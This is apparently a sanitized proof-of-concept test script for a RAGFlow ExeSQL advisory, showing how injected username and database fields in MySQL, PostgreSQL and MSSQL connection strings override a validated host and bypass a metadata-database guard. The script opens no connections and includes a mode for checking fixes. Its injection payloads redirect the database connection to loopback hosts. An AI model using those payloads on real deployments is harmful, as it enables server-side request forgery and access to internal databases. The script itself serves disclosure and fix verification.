#!/usr/bin/env python3
"""Sanitized local PoC replay for ragflow-1 (GHSA-8jjx-7959-p6jq, CWE-918/88).

Derived from the filed finding in cve-hunt-tracker (ragflow-exesql-dsn-ssrf):
ValidateDBHost checks only `conn.Host`, then exesqlDriverAndDSN splices attacker
controlled username/password/database into the driver DSN unescaped. Each SQL driver
parses those fields as structure and lets later fields override the validated host
(MySQL `db@tcp(host)/`, PostgreSQL duplicate `host=` keyword, MSSQL `;server=;port=`),
retargeting the dial to loopback/internal hosts.

Self-contained model: builds the exact DSN strings and parses them with replicas of
the driver grammars; nothing is dialed (no sockets, no network). The validated host
`1.1.1.1` is a syntactically public literal used only to pass ValidateDBHost. On
vulnerable logic the test FAILS; ``--check-fixed`` verifies escaping/rejection.
"""

from __future__ import annotations

import sys
from urllib.parse import parse_qs, unquote, urlsplit

VALIDATED_HOST = "1.1.1.1"
LOOPBACK = "127.0.0.1"


def is_metadata_db_raw(fields: dict[str, str]) -> bool:
    """Replica of exesql_params.go:85-89 raw field-equality guard."""
    return fields.get("database") == "rag_flow" and (
        fields.get("host") == "ragflow-mysql" or fields.get("password") == "infini_rag_flow"
    )


# ---------------------------------------------------------------- MySQL


def mysql_build_dsn(host: str, port: int, user: str, password: str, database: str, *, patched: bool) -> str:
    if patched:
        for label, value, bad in (
            ("username", user, ":@/?"),
            ("password", password, "@/"),
            ("database", database, "@/"),
        ):
            if any(ch in value for ch in bad):
                raise ValueError(f"ExeSQL: MySQL {label} contains a DSN delimiter (one of {bad})")
    return f"{user}:{password}@tcp({host}:{port})/{database}?parseTime=true&charset=utf8mb4"


def mysql_parse_dsn(dsn: str) -> dict[str, str]:
    """Replica of go-sql-driver/mysql ParseDSN: last '/', last '@' before it, first '('."""
    before_params = dsn.split("?", 1)[0]
    slash = before_params.rfind("/")
    net_path = before_params[:slash]
    db = before_params[slash + 1 :]
    at = net_path.rfind("@")
    userinfo = net_path[:at] if at != -1 else ""
    addr_part = net_path[at + 1 :] if at != -1 else net_path
    lpar, rpar = addr_part.find("("), addr_part.find(")")
    addr = addr_part[lpar + 1 : rpar] if lpar != -1 and rpar != -1 else addr_part
    user = userinfo.split(":", 1)[0]
    return {"user": user, "addr": addr, "database": db}


# ---------------------------------------------------------------- PostgreSQL


def pg_build_dsn(host: str, port: int, user: str, password: str, database: str, *, patched: bool) -> str:
    if patched:
        # URL DSN with escaped userinfo: injected spaces/keys stay inside the username value
        from urllib.parse import quote

        user_q = quote(user, safe="")
        pw_q = quote(password, safe="")
        db_q = quote(database, safe="")
        return f"postgres://{user_q}:{pw_q}@{host}:{port}/{db_q}?sslmode=disable"
    return f"host={host} port={port} user={user} password={password} dbname={database} sslmode=disable"


def pg_parse_dsn(dsn: str) -> dict[str, str]:
    """lib/pq keyword DSN: duplicate keys stored in a map, last value wins; URL DSN parsed as URL."""
    if dsn.startswith("postgres://") or dsn.startswith("postgresql://"):
        parsed = urlsplit(dsn)
        return {
            "host": parsed.hostname or "",
            "port": str(parsed.port or 5432),
            "user": unquote(parsed.username or ""),
            "database": unquote(parsed.path.lstrip("/")),
            "params": parse_qs(parsed.query).__repr__(),
        }
    out: dict[str, str] = {}
    for token in dsn.split():
        if "=" in token:
            key, value = token.split("=", 1)
            out[key] = value  # last duplicate wins
    return out


# ---------------------------------------------------------------- MSSQL


def mssql_build_dsn(host: str, port: int, user: str, password: str, database: str, *, patched: bool) -> str:
    if patched:
        from urllib.parse import quote

        db_q = quote(database, safe="")
        return f"sqlserver://{quote(user, safe='')}:{quote(password, safe='')}@{host}:{port}?database={db_q}"
    return f"server={host};port={port};user id={user};password={password};database={database}"


def mssql_parse_dsn(dsn: str) -> dict[str, str]:
    """go-mssqldb ADO/URL DSN: later ;key=value entries override earlier ones."""
    if dsn.startswith("sqlserver://"):
        parsed = urlsplit(dsn)
        q = parse_qs(parsed.query)
        return {
            "host": parsed.hostname or "",
            "port": str(parsed.port or 1433),
            "database": (q.get("database") or [""])[0],
        }
    out: dict[str, str] = {}
    for part in dsn.split(";"):
        if "=" in part:
            key, value = part.split("=", 1)
            out[key.strip().lower()] = value
    if "server" in out:
        out.setdefault("host", out["server"])
    return out


def main() -> int:
    patched = "--check-fixed" in sys.argv
    failures: list[str] = []

    # --- MySQL: database field injection (also bypasses the metadata-DB raw guard)
    try:
        dsn = mysql_build_dsn(
            VALIDATED_HOST, 3306, "u", "p", f"x@tcp({LOOPBACK}:62276)/rag_flow", patched=patched
        )
        parsed = mysql_parse_dsn(dsn)
        mysql_dial = parsed.get("addr") or parsed.get("host", "")
        print(
            f"mysql-database-injection: validated host {VALIDATED_HOST}:3306, effective dial {mysql_dial} "
            f"(db={parsed.get('database')})"
        )
        if mysql_dial != f"{VALIDATED_HOST}:3306":
            failures.append(f"mysql dialed {mysql_dial}")
    except ValueError as exc:
        print(f"mysql-database-injection: BLOCKED: {exc}")
        parsed = {}

    # --- PostgreSQL: username field injects duplicate host=/port= keywords
    try:
        dsn = pg_build_dsn(
            VALIDATED_HOST, 5432, f"attacker host={LOOPBACK} port=62276", "p", "db", patched=patched
        )
        parsed = pg_parse_dsn(dsn)
        pg_dial = f"{parsed.get('host')}:{parsed.get('port')}"
        print(f"postgres-username-injection: validated host {VALIDATED_HOST}:5432, effective dial {pg_dial}")
        if pg_dial != f"{VALIDATED_HOST}:5432":
            failures.append(f"postgres dialed {pg_dial}")
    except ValueError as exc:
        print(f"postgres-username-injection: BLOCKED: {exc}")

    # --- MSSQL: database field appends later server=/port= keywords
    try:
        dsn = mssql_build_dsn(
            VALIDATED_HOST, 1433, "u", "p", f"x;server={LOOPBACK};port=62276;database=rag_flow", patched=patched
        )
        parsed = mssql_parse_dsn(dsn)
        mssql_dial = f"{parsed.get('host')}:{parsed.get('port')}"
        print(f"mssql-database-injection: validated host {VALIDATED_HOST}:1433, effective dial {mssql_dial}")
        if mssql_dial != f"{VALIDATED_HOST}:1433":
            failures.append(f"mssql dialed {mssql_dial}")
    except ValueError as exc:
        print(f"mssql-database-injection: BLOCKED: {exc}")

    # --- Metadata-DB guard raw-equality bypass (MySQL database injection)
    if not patched:
        injected_fields = {"host": VALIDATED_HOST, "database": f"x@tcp(mysql:3306)/rag_flow", "password": "infini_rag_flow"}
        raw_guard = is_metadata_db_raw(injected_fields)
        parsed_db = mysql_parse_dsn(
            mysql_build_dsn(VALIDATED_HOST, 3306, "u", "p", injected_fields["database"], patched=False)
        )["database"]
        print(
            f"metadata-db guard raw_database_matches={raw_guard} parsed_database={parsed_db} "
            "(guard bypassed)" if not raw_guard and parsed_db == "rag_flow" else
            f"metadata-db guard raw_database_matches={raw_guard} parsed_database={parsed_db}"
        )
        if not raw_guard and parsed_db == "rag_flow":
            failures.append("metadata-db raw guard bypassed (parsed database is rag_flow)")
    else:
        # Fixed MySQL builder rejects the delimiter before any guard evaluation.
        try:
            mysql_build_dsn(VALIDATED_HOST, 3306, "u", "p", "x@tcp(mysql:3306)/rag_flow", patched=True)
            print("metadata-db guard: metadata database format rejected by DSN delimiter check")
        except ValueError as exc:
            print(f"metadata-db guard: BLOCKED: {exc}")

    # Control: clean fields still produce the validated target.
    control_ok = True
    if patched:
        c = mysql_parse_dsn(mysql_build_dsn(VALIDATED_HOST, 3306, "u", "p", "rag_flow", patched=True))
        control_ok = c["addr"] == f"{VALIDATED_HOST}:3306" and c["database"] == "rag_flow"
        pg = pg_parse_dsn(pg_build_dsn(VALIDATED_HOST, 5432, "attacker host=127.0.0.1 port=1", "p", "db", patched=True))
        print(f"control: legit MySQL DSN target={c['addr']} db={c['database']}; escaped PG host={pg.get('host')}")
        if pg.get("host") != VALIDATED_HOST:
            control_ok = False

    if failures:
        print(
            "FAILED: DSN-field injection retargeted all three drivers to loopback 127.0.0.1 (ValidateDBHost bypassed): "
            + "; ".join(failures)
        )
        return 1
    if not control_ok:
        print("FAILED: legitimate DSN building broke under the fix")
        return 1
    print("PASS: injection rejected/escaped for MySQL, PostgreSQL, and MSSQL; dial target stays at 1.1.1.1")
    return 0


if __name__ == "__main__":
    sys.exit(main())
